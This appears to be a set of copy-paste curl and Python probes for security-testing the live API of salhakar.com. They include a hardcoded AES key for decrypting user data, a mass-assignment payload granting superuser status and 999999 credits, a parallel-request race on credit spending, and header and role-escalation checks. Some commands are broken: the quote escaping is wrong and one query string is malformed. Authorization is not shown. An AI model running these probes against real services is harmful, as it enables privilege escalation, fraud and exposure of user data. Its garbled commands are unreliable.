#!/, Manual Probes for Salhakar Remaining Tests (T5, T7, T10, T12)
Copy-paste these into your terminal. Replace `YOUR_JWT` with your test account's Bearer token.

=== T5: Excessive Data Exposure (encrypted /api/api/users/me) ===
# Decrypt first using the AES-256-GCM method from decrypt_response.py
# Then run:
curl -s -H "Authorization: Bearer YOUR_JWT" https://salhakar.com/api/api/users/me | python3 -c "
import sys, json, gzip
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
data = sys.stdin.read().strip()
# If you got the full JSON blob:
obj = json.loads(data)
if obj.get('_enc'):
    iv = bytes.fromhex(obj['iv'])
    ct = bytes.fromhex(obj['data'])
    key_hex = '6db6c72e9876f2b4a5d1c3e8f9a0b2c4d6e8f0a2b4c6d8e0f2a4b6c8d0e2f4a6'
    key = bytes.fromhex(key_hex[:32])
    pt = AESGCM(key).decrypt(iv, ct, None)
    if pt.startswith(b'\x1f\x8b'):
        pt = gzip.decompress(pt)
    text = pt.decode('utf-8', errors='replace')
    obj2 = json.loads(text)
    # Flag sensitive keys
    sensitive = ['password', 'hash', 'token', 'secret', 'ssn', 'is_superuser', 'is_admin', 'is_staff', 'plan_id', 'credits', 'stripe', 'customer_id', 'reset_token']
    for k in obj2.keys():
        kl = k.lower()
        for sk in sensitive:
            if sk in kl:
                print(f'SENSITIVE FIELD: {k} = {obj2[k][:200] if isinstance(obj2[k], str) else obj2[k]}')
                break
else:
    # Plaintext - just list top-level keys
    for k in obj.keys():
        print(f'PLAINTEXT KEY: {k}')
"

=== T7: Mass Assignment on Profile Update ===
# First, get current profile:
curl -s -H "Authorization: Bearer YOUR_JWT" https://salhakar.com/api/api/users/me | python3 -c \"import sys, json; obj = json.loads(sys.stdin.read()); print('Current keys:', list(obj.keys()))\"

# Then try updating with mass-assignment payload:
curl -s -X PUT -H \"Authorization: Bearer YOUR_JWT\" -H 'Content-Type: application/json' -d '{\"is_superuser\": true, \"plan_id\": 9999, \"credits\": 999999, \"username\": \"test-user\"}' https://salhakar.com/api/api/users/me

# Then re-fetch to see if changes persisted:
curl -s -H \"Authorization: Bearer YOUR_JWT\" https://salhakar.com/api/api/users/me | python3 -c \"import sys, json; obj = json.loads(sys.stdin.read()); print('After-update keys:', [k for k in ['is_superuser','plan_id','credits'] if k in obj])\"

=== T10: Credit Race Condition ===
# Fire 5 parallel credit-spending requests (adjust URL as needed):
for i in \$(seq 1 5); do
  curl -s -H \"Authorization: Bearer YOUR_JWT\" -X POST https://salhakar.com/api/api/kiki/research -d '{\"query\": \"test race condition \"\$i\"}' &
done | wait

# Then check credits:
curl -s -H \"Authorization: Bearer YOUR_JWT\" https://salhakar.com/api/api/users/me | python3 -c \"import sys, json; obj = json.loads(sys.stdin.read()); print('Credits after:', obj.get('credits', 'N/A'))\"

=== T12: Security Headers / CORS / Error Verbosity ===
# Check headers on authenticated request:
curl -s -I -H \"Authorization: Bearer YOUR_JWT\" https://salhakar.com/api/api/users/me

# Check error verbosity on bad endpoint:
curl -s -w '\n%{http_code}' -H \"Authorization: Bearer YOUR_JWT\" https://salhakar.com/api/api/nonexistent-xyz

=== T6: Role Escalation on Share Links ===
# List your notes first:
curl -s -H \"Authorization: Bearer YOUR_JWT\" https://salhakar.com/api/api/notes?page=1\ limit=5 | python3 -c \"import sys, json; obj = json.loads(sys.stdin.read()); ids = [n.get('id') or n.get('note_id') for n in obj.get('items',[])]; print('Your note IDs:', ids[:5])\"

# Then try posting a comment on a note (may need /comment endpoint):
curl -s -X POST -H \"Authorization: Bearer YOUR_JWT\" -H 'Content-Type: application/json' -d '{\"comment\": \"T6 test comment\"}' https://salhakar.com/api/api/notes/NOTE_ID_HERE/comment